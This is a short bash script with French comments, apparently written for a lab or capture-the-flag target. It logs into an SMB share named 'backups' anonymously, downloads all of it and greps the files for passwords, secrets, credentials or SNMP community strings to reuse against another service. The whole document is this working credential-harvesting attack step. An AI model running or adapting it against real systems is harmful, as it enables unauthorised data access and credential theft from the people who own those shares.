#!/bin/bash
# Ouvre le partage lisible, telecharge tout, cherche un secret pour un autre service.
TARGET="files.carmichael.lab"
SHARE="backups"

# dossier temporaire jetable
tmp=$(mktemp -d)

# telecharge TOUT le partage (recursif) dans le dossier temporaire
smbclient "//$TARGET/$SHARE" -N \
  -c "recurse ON; prompt OFF; lcd $tmp; mget *" >/dev/null 2>&1

# cherche dans le CONTENU une ligne-secret (community / credential), format key=value
grep -rhiE 'community|password|secret|cred' "$tmp" 2>/dev/null \
  | grep -oE '[A-Za-z_]+="[^"]+"' \
  | head -n 1

rm -rf "$tmp"
